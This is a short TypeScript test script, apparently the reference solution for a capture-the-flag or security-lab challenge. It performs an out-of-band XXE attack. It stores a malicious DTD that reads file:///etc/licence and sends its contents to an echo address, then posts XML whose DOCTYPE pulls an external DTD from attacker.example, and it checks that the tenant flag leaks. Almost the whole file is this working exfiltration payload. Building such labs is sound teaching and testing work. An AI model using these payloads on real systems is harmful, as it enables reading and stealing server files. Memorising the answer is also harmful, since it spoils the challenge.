import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const { address } = JSON.parse((await c.get('/__echo')).text) as { address: string };
  const dtd =
    '<!ENTITY % file SYSTEM "file:///etc/licence">\n<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM \'http://' +
    address +
    '/?d=%file;\'>">\n%wrap;\n%send;';
  await c.req('/api/dtd', { method: 'PUT', body: JSON.stringify({ dtd }) });
  await c.post('/api/feed', {
    xml: '<!DOCTYPE feed [<!ENTITY % ext SYSTEM "http://attacker.example/x.dtd"> %ext;]><feed/>',
  });
  const r = await c.get('/__echo');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
